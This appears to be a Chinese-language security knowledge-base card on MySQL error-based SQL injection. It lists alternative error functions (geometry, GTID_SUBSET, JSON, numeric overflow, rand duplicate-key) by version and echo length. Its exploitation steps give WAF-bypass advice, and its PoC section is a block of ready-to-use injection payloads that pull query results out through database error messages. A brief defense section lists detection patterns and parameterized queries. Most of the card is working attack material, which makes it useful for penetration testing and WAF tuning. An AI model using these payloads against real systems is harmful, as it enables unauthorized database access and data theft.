---
id: web-generic-sqli-mysql-alternative-error-functions-version-matrix
title: MySQL 报错注入函数补全：几何函数/GTID_SUBSET/JSON/DOUBLE 与 BIGINT 溢出/rand 主键重复的版本与回显长度差异
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-alternative-error-based-functions
aliases:
- MySQL 报错函数家族
- LineString 报错注入
- GTID_SUBSET 报错
- JSON 报错注入
- DOUBLE 溢出报错
- BIGINT UNSIGNED 溢出
- rand 主键重复报错
- updatexml 被过滤的替代
tags:
- sqli
- mysql
- error-based
- extractvalue
- updatexml
- geometry
- gtid
- json
- integer-overflow
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V737
  verified_at: '2026-11-14T06:45:23+08:00'
  notes: 已对照原文核对：几何函数(5.0+)、GTID_SUBSET(5.6+)、json_keys/depth/length(5.7.8+)、exp/pow DOUBLE 溢出(5.5+)、BIGINT UNSIGNED 溢出、RAND(98) 主键重复(4.1+, 约64字节)、updatexml/extractvalue(5.1+, 约32字节) 的版本下限与长度差异及 PoC 均与原文一致；去掉原文未标注的 JSON 回显长度断言。与既有 error-based-extraction 卡为同族不同函数集（dedup related），dedup_review 理由成立。未执行 PoC。
---

## 一句话结论

当 `updatexml`/`extractvalue` 被 WAF 拦截或目标函数不可用时，MySQL 还有一整族可把子查询结果带进错误信息的函数/表达式：几何函数（`LineString`/`Polygon`/`GeometryCollection` 等，5.0+，回显无长度限制）、`GTID_SUBSET`（5.6+，无长度限制）、`json_keys`/`json_depth`/`json_length`（5.7.8+）、`exp`/`pow` 的 DOUBLE 溢出（5.5+）、BIGINT UNSIGNED 溢出以及 `rand` 主键重复（4.1+，约 64 字节）——它们的回显长度与版本边界各不相同，适合按目标版本和过滤规则替换使用。

## 原理

- **报错回显的本质**：函数把“非法的参数值”写进错误信息；只要错误信息被应用回显，把子查询结果拼进该参数即可外带数据。不同函数只是不同的“求值并报错”通道。
- **几何类函数**：`LineString()`、`Polygon()`、`GeometryCollection()`、`MultiPoint()`、`MultiLineString()`、`MultiPolygon()` 在解析期间发现非法几何值时抛错，错误信息包含输入值；MySQL >= 5.0，回显没有长度限制，适合一次带出长字符串。
- **`GTID_SUBSET`**：对格式错误的 GTID 集规范报错并带出参数内容；MySQL >= 5.6，回显无长度限制。
- **JSON 函数**：`json_keys`/`json_depth`/`json_length` 对格式错误的 JSON 字符串报错并带出内容；MySQL >= 5.7.8；原文未标注回显长度上限。
- **数值溢出**：`exp(~1+(select * from ({payload})a))` 与 `pow(9,~1+(...))` 触发 `DOUBLE value is out of range`；`(1+(IF((SELECT * FROM ({payload})s), ~0, ~0)))` 触发 BIGINT UNSIGNED 超出 `2^64-1` 的报错。MySQL >= 5.5，少部分版本能带出数据，回显无长度限制。
- **`rand` 主键重复**：`CONCAT(({payload}), RAND(98)>0.5)` 放进派生表并按该列 GROUP BY，`RAND()` 的多次计算使聚合生成的临时表主键重复，报错带出拼接值；MySQL >= 4.1，`RAND(98)` 种子下表行数大于 1 即可触发，回显最大约 64 字节。
- **`updatexml`/`extractvalue` 的边界**：MySQL >= 5.1，回显最大约 32 字节，第一个字符为 `*` 时不计入长度；长数据需 `SUBSTR` 分段。当这两个函数被拦截时，上述函数是首选替代。

## 触发条件

- 存在 SQL 注入且页面回显数据库错误（或错误写入可访问日志）。
- 目标 MySQL 版本满足所选函数的版本下限（见原理）。
- 当前数据库用户可执行对应函数；WAF 未拦截该函数名/表达式。

## 利用步骤

1. 先确认报错回显可用与数据库版本：`SELECT @@version` 或先触发语法错误。
2. 按版本选函数：5.0/5.6 优先几何函数与 GTID；5.7.8+ 可用 JSON 函数；数值溢出版本通用性好但“少部分版本能出数据”。
3. 用 `concat(0x2a, (SELECT ...))` 拼接查询结果（`0x2a` 即 `*`，方便定位；对 updatexml/extractvalue 注意首字符不计长度）。
4. 长数据用 `SUBSTR` 分段；多行数据可用 `GROUP_CONCAT` 拼进单次报错或走 rand 主键重复方案。
5. 函数被 WAF 拦截时逐个替换（几何函数名、`GTID_SUBSET`、`json_*`），并配合大小写/注释/内联注释拆分。

## PoC

```sql
-- 几何函数（5.0+，无长度限制）
SELECT * FROM information_schema.tables WHERE 1=1 AND LineString((select 1 from (select * from ({payload})a)b));
SELECT * FROM information_schema.tables WHERE 1=1 AND Polygon((select 1 from (select * from ({payload})a)b));
SELECT * FROM information_schema.tables WHERE 1=1 AND GeometryCollection((select 1 from (select * from ({payload})a)b));
SELECT * FROM information_schema.tables WHERE 1=1 AND MultiPoint((select 1 from (select * from ({payload})a)b));
SELECT * FROM information_schema.tables WHERE 1=1 AND MultiLineString((select 1 from (select * from ({payload})a)b));
SELECT * FROM information_schema.tables WHERE 1=1 AND MultiPolygon((select 1 from (select * from ({payload})a)b));

-- GTID（5.6+，无长度限制）
SELECT * FROM information_schema.tables WHERE 1=1 AND GTID_SUBSET(({payload}),1);

-- JSON（5.7.8+）
SELECT * FROM information_schema.tables WHERE 1=1 AND json_keys(concat(0x2a,({payload})));
SELECT * FROM information_schema.tables WHERE 1=1 AND json_depth(concat(0x2a,({payload})));
SELECT * FROM information_schema.tables WHERE 1=1 AND json_length(concat(0x2a,({payload})));

-- DOUBLE 溢出（5.5+）
SELECT * FROM information_schema.tables WHERE 1=1 AND exp(~1+(select * from ({payload})a));
SELECT * FROM information_schema.tables WHERE 1=1 AND pow(9,~1+(select * from ({payload})a));

-- BIGINT UNSIGNED 溢出（5.5+）
SELECT * FROM information_schema.tables WHERE 1=1 and (1+(IF((SELECT * FROM ({payload})s), ~0, ~0)));

-- rand 主键重复（4.1+，64 字节）
SELECT * FROM information_schema.tables WHERE 1=1 AND (SELECT 1 FROM (SELECT MIN(1),CONCAT(({payload}), RAND(98)>0.5)x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a limit 1);
```

## 变体与关联

- `updatexml`/`extractvalue`/`floor(rand)`/`exp` 的基础用法见 [[web-generic-sqli-error-based-extraction]]；本卡补全的是被过滤或版本不支持时的替代函数矩阵。
- 报错不可见时改用布尔/时间盲注或 DNS 带外，见 [[web-generic-sqli-dnslog-oob-exfiltration]]。
- 同一思路可迁移到其他数据库的“错误信息带值”函数（MSSQL 类型转换、Oracle `utl_inaddr` 等）。

## 检测与防御

- 参数化查询；生产关闭详细数据库错误，统一错误页。
- WAF 规则覆盖几何函数、`GTID_SUBSET`、`json_keys`/`json_depth`/`json_length`、`exp(~`、`pow(`、`RAND(` 与 `GROUP BY` 组合等特征。
- 数据库账号最小权限；监控同一参数高频触发语法/函数错误。
